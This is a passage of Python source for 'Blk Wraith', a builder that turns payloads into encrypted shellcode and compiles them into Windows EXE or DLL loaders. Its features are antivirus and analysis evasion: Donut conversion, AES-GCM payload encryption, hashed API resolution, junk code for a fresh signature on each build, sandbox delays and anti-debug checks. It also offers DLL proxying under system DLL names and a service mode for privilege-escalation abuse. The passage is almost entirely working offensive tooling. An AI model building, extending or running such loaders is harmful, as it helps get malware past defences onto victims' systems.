        "@@ARRAYS@@": arrays,
        "@@JUNK_FUNCS@@": generate_junk_functions(random.randint(1, 2)),
        "@@CHECK_DBG_FUNC@@": chk_func,
        "@@PROXY_C@@": proxy_c,
        "@@DELAY_CODE@@": delay_code,
        "@@DBG_CODE@@": dbg_code,
        "@@JUNK1@@": generate_junk_lines(random.randint(1, 3)),
        "@@JUNK2@@": generate_junk_lines(random.randint(1, 3)),
        "@@ENTRY_CODE@@": entry_code,
        "@@BC_XOR@@": f"0x{bc_xor:02x}",
        "@@H_NTDLL@@": f"0x{wide_hash_ci('ntdll.dll'):08X}u",
        "@@H_KERNEL32@@": f"0x{wide_hash_ci('kernel32.dll'):08X}u",
        "@@H_NT_ALLOC@@": f"0x{api_hash('NtAllocateVirtualMemory'):08X}u",
        "@@H_NT_PROT@@": f"0x{api_hash('NtProtectVirtualMemory'):08X}u",
        "@@H_NT_FREE@@": f"0x{api_hash('NtFreeVirtualMemory'):08X}u",
        "@@H_NT_FLUSH@@": f"0x{api_hash('NtFlushInstructionCache'):08X}u",
        "@@H_NT_CTHR@@": f"0x{api_hash('NtCreateThreadEx'):08X}u",
        "@@H_NT_WAIT@@": f"0x{api_hash('NtWaitForSingleObject'):08X}u",
        "@@H_NT_CLOSE@@": f"0x{api_hash('NtClose'):08X}u",
        "@@H_NT_DELAY@@": f"0x{api_hash('NtDelayExecution'):08X}u",
        "@@H_NT_TIME@@": f"0x{api_hash('NtQuerySystemTime'):08X}u",
        "@@H_NT_QUERY@@": f"0x{api_hash('NtQueryInformationProcess'):08X}u",
        "@@H_LOADLIB@@": f"0x{api_hash('LoadLibraryA'):08X}u",
        "@@H_BC_OPEN@@": f"0x{api_hash('BCryptOpenAlgorithmProvider'):08X}u",
        "@@H_BC_SET@@": f"0x{api_hash('BCryptSetProperty'):08X}u",
        "@@H_BC_GEN@@": f"0x{api_hash('BCryptGenerateSymmetricKey'):08X}u",
        "@@H_BC_DEC@@": f"0x{api_hash('BCryptDecrypt'):08X}u",
        "@@H_BC_DKY@@": f"0x{api_hash('BCryptDestroyKey'):08X}u",
        "@@H_BC_CLOSE@@": f"0x{api_hash('BCryptCloseAlgorithmProvider'):08X}u",
        "@@CI_W@@": n["ci_w"],
        "@@CI_A@@": n["ci_a"],
        "@@API_H@@": n["api_h"],
        "@@GET_PEB@@": n["get_peb"],
        "@@FIND_MOD@@": n["find_mod"],
        "@@FIND_EXP@@": n["find_exp"],
        "@@RESOLVE@@": n["resolve"],
        "@@WIPE@@": n["wipe"],
        "@@CHK_DBG@@": n["chk_dbg"],
        "@@RUN@@": n["run"],
        "@@SPAWN_WAIT@@": n["spawn_wait"],
        "@@SPAWN_DETACH@@": n["spawn_detach"],
        "@@P_ALLOC@@": n["p_alloc"],
        "@@P_PROT@@": n["p_prot"],
        "@@P_FREE@@": n["p_free"],
        "@@P_FLUSH@@": n["p_flush"],
        "@@P_CTHR@@": n["p_cthr"],
        "@@P_WAIT@@": n["p_wait"],
        "@@P_CLOSE@@": n["p_close"],
        "@@P_DELAY@@": n["p_delay"],
        "@@P_TIME@@": n["p_time"],
        "@@P_QUERY@@": n["p_query"],
        "@@P_LOADLIB@@": n["p_loadlib"],
        "@@KEY_A@@": n["key_a"],
        "@@KEY_B@@": n["key_b"],
        "@@NONCE@@": n["nonce"],
        "@@TAG@@": n["tag"],
        "@@BC_NAME@@": n["bc_name"],
    }
    source = template
    for token, value in replacements.items():
        source = source.replace(token, value)
    return source


# \u2500\u2500\u2500 PE to Shellcode (Donut) \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def is_pe_payload(payload_path: str) -> bool:
    """Return True if the file has a valid DOS/PE header (EXE, DLL, .NET assembly)."""
    try:
        with open(payload_path, "rb") as f:
            head = f.read(0x40)
            if len(head) < 0x40 or head[:2] != b"MZ":
                return False
            e_lfanew = struct.unpack_from("<I", head, 0x3C)[0]
            f.seek(e_lfanew)
            return f.read(4) == b"PE\0\0"
    except OSError:
        return False


def find_donut(explicit_path: str = None):
    """Locate the Donut generator.

    Returns (backend, location) where backend is "cli", "module" or None.
    The CLI generator is preferred; the donut-shellcode Python module is used
    as a fallback when no binary is available.
    """
    if explicit_path:
        if not os.path.isfile(explicit_path):
            print(f"  [!] Donut generator not found: {explicit_path}")
            sys.exit(1)
        return "cli", explicit_path

    for candidate in ("donut", "donut.exe"):
        found = shutil.which(candidate)
        if found:
            return "cli", found

    try:
        import donut  # noqa: F401
        return "module", None
    except ImportError:
        return None, None


def pe_subsystem(pe_path: str):
    """Return the PE subsystem value (2=GUI, 3=console) or None."""
    if HAS_PEFILE:
        try:
            pe = pefile.PE(pe_path, fast_load=True)
            subsystem = pe.OPTIONAL_HEADER.Subsystem
            pe.close()
            return subsystem
        except Exception:
            pass
    try:
        with open(pe_path, "rb") as f:
            head = f.read(0x40)
            e_lfanew = struct.unpack_from("<I", head, 0x3C)[0]
            f.seek(e_lfanew + 24 + 68)
            return struct.unpack("<H", f.read(2))[0]
    except (OSError, struct.error):
        return None


def detect_pe_arch(pe_path: str):
    """Best-effort architecture detection for a PE input (x86 or x64)."""
    if not HAS_PEFILE:
        return None
    try:
        pe = pefile.PE(pe_path)
        machine = pe.FILE_HEADER.Machine
        arch = None
        if machine == 0x8664:
            arch = "x64"
        elif machine == 0x14c:
            arch = "x86"
            # IL-only assemblies default to x64 unless they require a 32-bit host
            clr = pe.OPTIONAL_HEADER.DATA_DIRECTORY[
                pefile.DIRECTORY_ENTRY["IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR"]]
            if clr.VirtualAddress:
                off = pe.get_offset_from_rva(clr.VirtualAddress)
                flags = struct.unpack_from("<I", pe.__data__, off + 16)[0]
                if flags & 0x1 and not flags & 0x2:
                    arch = "x64"
        pe.close()
        return arch
    except Exception:
        return None


# Donut CLI switches mapped to the keyword arguments accepted by the
# donut-shellcode Python module. None means the value is managed by Blk
# Wraith (input/output/format) and is ignored.
_DONUT_OPT_MAP = {
    "a": "arch", "arch": "arch",
    "b": "bypass", "bypass": "bypass",
    "k": "headers", "headers": "headers",
    "c": "cls", "class": "cls",
    "d": "appdomain", "domain": "appdomain",
    "e": "entropy", "entropy": "entropy",
    "f": None, "format": None,
    "i": None, "input": None, "file": None,
    "j": "decoy", "decoy": "decoy",
    "m": "method", "method": "method", "function": "method",
    "n": "modname", "modname": "modname",
    "o": None, "output": None,
    "p": "params", "params": "params", "args": "params",
    "r": "runtime", "runtime": "runtime",
    "s": "server", "server": "server",
    "t": "thread", "thread": "thread",
    "w": "unicode", "unicode": "unicode",
    "x": "exit_opt", "exit": "exit_opt",
    "y": "oep", "fork": "oep", "oep": "oep",
    "z": "compress", "compress": "compress",
}
_DONUT_INT_OPTS = {"arch", "bypass", "headers", "compress", "entropy", "exit_opt",
                   "thread", "unicode"}
# All mapped Donut switches take a value; -t/--thread and -w/--unicode expect 0/1.


def parse_donut_args(extra_args: str) -> dict:
    """Translate a Donut command line into donut-shellcode module keywords.

    Accepts the same forms as the Donut CLI: -p value, -pvalue, --params value,
    --params=value and --params:value.
    """
    opts = {}
    tokens = shlex.split(extra_args)
    i = 0
    while i < len(tokens):
        token = tokens[i]
        if not token.startswith("-") or token in ("-", "--"):
            raise ValueError(f"unexpected argument {token!r}")
        long_form = token.startswith("--")
        body = token[2:] if long_form else token[1:]
        inline = None
        if long_form:
            cuts = [idx for idx in (body.find(":"), body.find("=")) if idx != -1]
            if cuts:
                cut = min(cuts)
                body, inline = body[:cut], body[cut + 1:]
        else:
            inline = body[1:] or None
            body = body[:1]
        if not body or body not in _DONUT_OPT_MAP:
            raise ValueError(f"unknown or unsupported Donut option {token!r}")
        key = _DONUT_OPT_MAP[body]
        if key is None:
            # -i/-o/-f are controlled by Blk Wraith; consume but ignore them
            if inline is None and i + 1 < len(tokens):
                i += 1
        else:
            if inline is None:
                i += 1
                if i >= len(tokens):
                    raise ValueError(f"Donut option {token!r} requires a value")
                inline = tokens[i]
            if key in _DONUT_INT_OPTS:
                try:
                    inline = int(inline, 0)
                except ValueError:
                    raise ValueError(
                        f"Donut option {token!r} expects a number, got {inline!r}")
            opts[key] = inline
        i += 1
    return opts


def pe_to_shellcode(pe_path: str, donut_bin: str = None, arch: str = "x64",
                    extra_args: str = "") -> bytes:
    """Convert a Windows PE (EXE/DLL/.NET assembly) into raw Donut shellcode."""
    backend, donut_path = find_donut(donut_bin)
    if not backend:
        print("  [!] Donut was not found \u2014 required to convert EXE/DLL payloads")
        print("      Install with: pip install donut-shellcode")
        print("      Or build from source: git clone https://github.com/TheWover/donut && cd donut && make")
        print("      Then pass --donut /path/to/donut")
        sys.exit(1)

    arch_code = {"x86": 1, "x64": 2, "both": 3}[arch]
    print(f"  [*] Converting {os.path.basename(pe_path)} to shellcode with Donut (arch={arch})...")

    if backend == "cli":
        with tempfile.TemporaryDirectory() as tmpdir:
            out_path = os.path.join(tmpdir, "donut.bin")
            cmd = [donut_path, "-f", "1", "-a", str(arch_code), "-o", out_path]
            if extra_args:
                cmd.extend(shlex.split(extra_args))
            cmd.append(os.path.abspath(pe_path))
            result = subprocess.run(cmd, capture_output=True, text=True)
            if result.returncode != 0 or not os.path.isfile(out_path):
                print(f"  [!] Donut failed (exit {result.returncode}):")
                output = (result.stdout + result.stderr).strip()
                if output:
                    print("\n".join(f"      {line}" for line in output.splitlines()))
                sys.exit(1)
            with open(out_path, "rb") as f:
                shellcode = f.read()
    else:
        import donut
        abs_pe = os.path.abspath(pe_path)
        module_opts = {}
        if extra_args:
            try:
                module_opts = parse_donut_args(extra_args)
            except ValueError as e:
                print(f"  [!] Invalid --donut-args: {e}")
                sys.exit(1)
            if "arch" in module_opts:
                module_opts.pop("arch")
                print("  [!] Ignoring architecture in --donut-args \u2014 use --donut-arch")
        # The donut-shellcode module drops a loader.bin in the current
        # directory; run it inside a throwaway temp dir to keep cwd clean.
        prev_cwd = os.getcwd()
        try:
            with tempfile.TemporaryDirectory(prefix="blk-wraith-donut-") as workdir:
                os.chdir(workdir)
                try:
                    shellcode = donut.create(file=abs_pe, arch=arch_code,
                                             **module_opts)
                finally:
                    os.chdir(prev_cwd)
        except Exception as e:
            print(f"  [!] Donut module failed: {e}")
            sys.exit(1)

    if not shellcode:
        print("  [!] Donut returned an empty shellcode blob")
        sys.exit(1)

    print(f"  [+] Donut shellcode: {len(shellcode):,} bytes")
    return bytes(shellcode)


def load_payload(payload_path: str, donut_bin: str = None, donut_arch: str = "x64",
                 donut_args: str = "") -> bytes:
    """Read raw shellcode, or convert a PE input into shellcode first."""
    if is_pe_payload(payload_path):
        print(f"  [*] PE payload detected: {os.path.basename(payload_path)}")
        return pe_to_shellcode(payload_path, donut_bin, donut_arch, donut_args)
    with open(payload_path, "rb") as f:
        return f.read()


# \u2500\u2500\u2500 Build Logic \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def check_tools(arch: str = "x64"):
    """Verify the mingw toolchain for the loader architecture is available."""
    prefix = "i686-w64-mingw32" if arch == "x86" else "x86_64-w64-mingw32"
    tools = {
        f"{prefix}-gcc":     "compiler",
        f"{prefix}-objcopy": "objcopy",
    }
    for tool, label in tools.items():
        if subprocess.run(["which", tool], capture_output=True).returncode != 0:
            print(f"  [!] {label} not found: {tool}")
            print("      Install with: sudo apt install mingw-w64")
            sys.exit(1)


def encrypt_payload(shellcode: bytes, show_key: bool = False) -> tuple:
    """AES-256-GCM encrypt raw shellcode. Returns (ciphertext, key, nonce, tag)."""
    key = os.urandom(32)
    nonce = os.urandom(12)
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    encrypted, tag = cipher.encrypt_and_digest(shellcode)
    print(f"  [*] Shellcode size: {len(shellcode):,} bytes")
    print(f"  [*] Encrypted size: {len(encrypted):,} bytes (+16-byte GCM tag)")
    print("  [*] Cipher:         AES-256-GCM (authenticated)")
    if show_key:
        print(f"  [*] AES-256 Key:    {key.hex()}")
        print(f"  [*] Nonce:          {nonce.hex()}")
        print(f"  [*] Tag:            {tag.hex()}")
    else:
        print("  [*] Key material:   embedded split/obfuscated (use --show-key to display)")
    return encrypted, key, nonce, tag


def build(payload_path: str, output_path: str, fmt: str, delay: int, proxy: bool,
          service: bool = False, service_name: str = DEFAULT_SERVICE_NAME,
          donut_bin: str = None, donut_arch: str = "x64", donut_args: str = "",
          console: bool = None, anti_debug: bool = False, show_key: bool = False):
    """Encrypt payload and compile into the specified format."""
    loader_arch = "x86" if donut_arch == "x86" else "x64"
    if loader_arch == "x86":
        compiler = "i686-w64-mingw32-gcc"
        objcopy  = "i686-w64-mingw32-objcopy"
        obj_format = "pe-i386"
        obj_bfd_arch = "i386"
    else:
        compiler = "x86_64-w64-mingw32-gcc"
        objcopy  = "x86_64-w64-mingw32-objcopy"
        obj_format = "pe-x86-64"
        obj_bfd_arch = "i386:x86-64"

    if console is None:
        # Keep console payloads attached to a console so their output and
        # errors are visible; raw shellcode stays silent by default.
        console = (fmt == "exe" and is_pe_payload(payload_path)
                   and pe_subsystem(payload_path) == 3)
    elif fmt != "exe":
        console = False

    output_full = os.path.abspath(output_path)
    output_dir = os.path.dirname(output_full)
    if output_dir:
        os.makedirs(output_dir, exist_ok=True)

    # \u2500\u2500\u2500 Handle DLL proxying \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
    proxy_c = ""
    proxy_asm = ""
    proxy_dll_name = None
    proxy_enabled = False

    if proxy and fmt == "dll" and loader_arch == "x86":
        print("  [!] --proxy currently generates x64 trampolines only")
        sys.exit(1)

    if proxy and fmt == "dll":
        dll_name = os.path.basename(output_path)
        proxy_dll_name = os.path.splitext(dll_name)[0]
        orig_dll_path = os.path.join(os.getcwd(), proxy_dll_name + "_orig.dll")

        if os.path.isfile(orig_dll_path):
            print(f"  [*] Using existing {proxy_dll_name}_orig.dll for proxy exports")
        else:
            print(f"  [*] Downloading real {dll_name} from Microsoft...")
            if not download_dll(dll_name, orig_dll_path):
                print(f"  [!] Could not download {dll_name}")
                print(f"  [!] Manually place the real DLL at: {orig_dll_path}")
                sys.exit(1)

        exports = get_dll_exports(orig_dll_path)
        if not exports:
            print("  [!] No exports found \u2014 proxy will not work")
            sys.exit(1)

        print(f"  [+] Found {len(exports)} named exports to proxy")
        print(f"  [*] Generating proxy C source and ASM trampolines...")
        proxy_c = generate_proxy_c(exports, proxy_dll_name)
        proxy_asm = generate_proxy_asm(exports)
        proxy_enabled = True

    elif proxy and fmt == "exe":
        print("  [!] --proxy is only supported with --dll, ignoring")

    # \u2500\u2500\u2500 Encrypt and build \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
    shellcode = load_payload(payload_path, donut_bin, donut_arch, donut_args)
    encrypted, key, nonce, tag = encrypt_payload(shellcode, show_key)
    source = generate_source(key, nonce, tag, fmt, delay, proxy_c, service,
                             service_name, console, anti_debug)

    with tempfile.TemporaryDirectory() as tmpdir:
        enc_path = os.path.join(tmpdir, "payload.enc")
        obj_path = os.path.join(tmpdir, "payload_enc.o")
        c_path   = os.path.join(tmpdir, "loader.c")
        asm_path = os.path.join(tmpdir, "trampolines.S")

        with open(enc_path, "wb") as f:
            f.write(encrypted)

        print("  [*] Converting encrypted payload to object file...")
        objcopy_cmd = [objcopy, "-I", "binary", "-O", obj_format, "-B", obj_bfd_arch]
        if loader_arch == "x86":
            # i686 COFF underscores C symbols; align objcopy's labels with them
            objcopy_cmd += [
                "--redefine-sym", "_binary_payload_enc_start=__binary_payload_enc_start",
                "--redefine-sym", "_binary_payload_enc_end=__binary_payload_enc_end",
            ]
        objcopy_cmd += ["--rename-section", ".data=.rdata", "payload.enc", obj_path]
        result = subprocess.run(objcopy_cmd, cwd=tmpdir, capture_output=True, text=True)

        if result.returncode != 0:
            print(f"  [!] objcopy failed:\n{result.stderr}")
            sys.exit(1)

        with open(c_path, "w") as f:
            f.write(source)

        print(f"  [*] Compiling {output_path} ({fmt.upper()})...")

        compile_cmd = [
            compiler, "-Os", "-s", "-fno-ident", "-fno-builtin", "-nostartfiles",
            "-fno-asynchronous-unwind-tables", "-fno-unwind-tables",
            "-ffunction-sections", "-fdata-sections",
            "-Wl,--gc-sections", "-Wl,--gc-keep-exported",
        ]
        if loader_arch == "x86":
            entry_sym = "_DllMain@12" if fmt == "dll" else "_entry"
        else:
            entry_sym = "DllMain" if fmt == "dll" else "entry"
        compile_cmd += ["-Wl,-e," + entry_sym]

        if fmt == "dll":
            compile_cmd += ["-shared"]

        compile_cmd += [
            "-mconsole" if console else "-mwindows",
            "-o", output_full,
            c_path,
            obj_path,
        ]

        # Add ASM trampolines if proxying
        if proxy_enabled:
            with open(asm_path, "w") as f:
                f.write(proxy_asm)
            compile_cmd.append(asm_path)

        if service:
            compile_cmd.append("-ladvapi32")

        result = subprocess.run(compile_cmd, capture_output=True, text=True)

        if result.returncode != 0:
            print(f"  [!] Compilation failed:\n{result.stderr}")
            sys.exit(1)

    file_size = os.path.getsize(output_full)
    print()
    print(f"  [+] Success! Built {output_path} ({file_size:,} bytes)")
    print(f"  [+] Format: {fmt.upper()}")
    print(f"  [+] Architecture: {'x86 (32-bit)' if loader_arch == 'x86' else 'x64'}")
    if fmt == "exe":
        print(f"  [+] Subsystem: {'console' if console else 'windows (no console)'}")
    if delay > 0:
        print(f"  [+] Sandbox delay: {delay}s")
    if proxy_enabled:
        print(f"  [+] Proxy mode: runtime forwarding to System32\\{proxy_dll_name}.dll")
        print(f"  [+] Single DLL deployment \u2014 no _orig.dll needed on target!")
    if service:
        print(f"  [+] Service mode: dispatcher registered as \"{service_name}\"")
        print(f"  [+] Falls back to direct execution when not started by the SCM")
    print(f"  [+] Unique binary \u2014 rebuild anytime for a fresh signature")


def banner():
    print("""
Blk Wraith v1.0 - Hardened AES-256-GCM Encrypted Shellcode Loader
Inspired from Kairos Evader by Tyler Ramsbey
""")


def main():
    banner()
    parser = argparse.ArgumentParser(
        description=f"{TOOL} v{VERSION} \u2014 Hardened AES-256-GCM Encrypted Shellcode Loader Builder (inspired from Kairos Evader by Tyler Ramsbey)"
    )
    parser.add_argument(
        "--payload", "-p",
        required=True,
        help="Path to raw shellcode (payload.bin) or a Windows PE (.exe/.dll/.NET assembly) to convert with Donut"
    )
    parser.add_argument(
        "--delay",
        type=int,
        default=0,
        help="Seconds to sleep before decryption for sandbox evasion (default: 0)"
    )
    parser.add_argument(
        "--donut",
        metavar="PATH",
        default=None,
        help="Path to the Donut generator (default: auto-detect 'donut' in PATH or the donut-shellcode Python module)"
    )
    parser.add_argument(
        "--donut-arch",
        choices=["x64", "x86", "both"],
        default=None,
        help="Architecture for Donut shellcode and the generated loader (default: auto-detect from the PE input, otherwise x64)"
    )
    parser.add_argument(
        "--donut-args",
        metavar="ARGS",
        default="",
        help='Extra arguments passed to Donut, e.g. -c Namespace.Class -m Method -p "arg1 arg2"'
    )
    parser.add_argument(
        "--proxy",
        action="store_true",
        default=False,
        help="Enable DLL proxying \u2014 auto-downloads real DLL and generates runtime forwarding stubs (DLL mode only)"
    )
    console_group = parser.add_mutually_exclusive_group()
    console_group.add_argument(
        "--console",
        dest="console",
        action="store_true",
        default=None,
        help="Build the EXE with a console subsystem so payload output is visible (default: matches the input PE subsystem)"
    )
    console_group.add_argument(
        "--gui",
        dest="console",
        action="store_false",
        help="Build the EXE with a Windows subsystem so it runs without a console window"
    )
    parser.add_argument(
        "--service",
        action="store_true",
        default=False,
        help="Build the EXE as a Windows service binary (SCM dispatcher + status reporting) for service abuse / privilege escalation (EXE mode only)"
    )
    parser.add_argument(
        "--service-name",
        metavar="NAME",
        default=DEFAULT_SERVICE_NAME,
        help="Service name registered with the SCM when using --service \u2014 set it to the target service for unquoted path or weak service permission abuse (default: WraithService)"
    )
    parser.add_argument(
        "--anti-debug",
        action="store_true",
        default=False,
        help="Insert PEB/NtQueryInformationProcess anti-debug checks; the payload is skipped when a debugger is detected"
    )
    parser.add_argument(
        "--show-key",
        action="store_true",
        default=False,
        help="Print the per-build AES-256-GCM key, nonce and tag (hidden by default)"
    )
    parser.add_argument(
        "--seed",
        type=int,
        default=None,
        metavar="N",
        help="Seed source randomization for reproducible builds (crypto key/nonce stay random)"
    )

    output = parser.add_mutually_exclusive_group(required=True)
    output.add_argument(
        "--dll", "-d",
        metavar="FILENAME",
        help="Build as DLL (e.g. comctl32.dll)"
    )
    output.add_argument(
        "--exe", "-e",
        metavar="FILENAME",
        help="Build as EXE (e.g. updater.exe)"
    )
    argv = sys.argv[1:]
    merged = []
    i = 0
    while i < len(argv):
        if argv[i] == "--donut-args" and i + 1 < len(argv):
            merged.append("--donut-args=" + argv[i + 1])
            i += 2
        else:
            merged.append(argv[i])
            i += 1
    args = parser.parse_args(merged)

    if args.seed is not None:
        random.seed(args.seed)

    if not os.path.isfile(args.payload):
        print(f"  [!] Payload not found: {args.payload}")
        sys.exit(1)

    if args.proxy and args.dll and not HAS_PEFILE:
        print("  [!] --proxy requires pefile. Install with: pip install pefile")
        sys.exit(1)

    if args.service and args.dll:
        print("  [!] --service is only supported with --exe")
        sys.exit(1)

    if args.console is True and args.dll:
        print("  [!] --console is only supported with --exe")
        sys.exit(1)

    is_pe = is_pe_payload(args.payload)
    arch = args.donut_arch
    if arch is None:
        arch = "x64"
        if is_pe:
            detected = detect_pe_arch(args.payload)
            if detected:
                arch = detected
                print(f"  [*] Detected payload architecture: {arch}")

    if is_pe:
        backend, _ = find_donut(args.donut)
        if not backend:
            print("  [!] Payload is a Windows PE but Donut was not found")
            print("      Install with: pip install donut-shellcode")
            print("      Or build from source: git clone https://github.com/TheWover/donut && cd donut && make")
            print("      Then pass --donut /path/to/donut")
            sys.exit(1)
    elif args.donut_args:
        print("  [!] --donut-args is only used when the payload is a PE file")

    if is_pe:
        has_params = False
        if args.donut_args:
            try:
                has_params = "params" in parse_donut_args(args.donut_args)
            except ValueError:
                has_params = True  # surfaced again during conversion
        if not has_params and pe_subsystem(args.payload) == 3:
            print("  [*] No payload arguments supplied \u2014 the PE will run with an empty command line")
            print("      Use --donut-args '-p \"...\"' if the payload expects arguments")

    check_tools(arch)

    if args.dll:
        build(args.payload, args.dll, "dll", args.delay, args.proxy,
              donut_bin=args.donut, donut_arch=arch, donut_args=args.donut_args,
              console=args.console, anti_debug=args.anti_debug,
              show_key=args.show_key)
    else:
        build(args.payload, args.exe, "exe", args.delay, args.proxy, args.service, args.service_name,
              donut_bin=args.donut, donut_arch=arch, donut_args=args.donut_args,
              console=args.console, anti_debug=args.anti_debug,
              show_key=args.show_key)

    print()


if __name__ == "__main__":
    main()
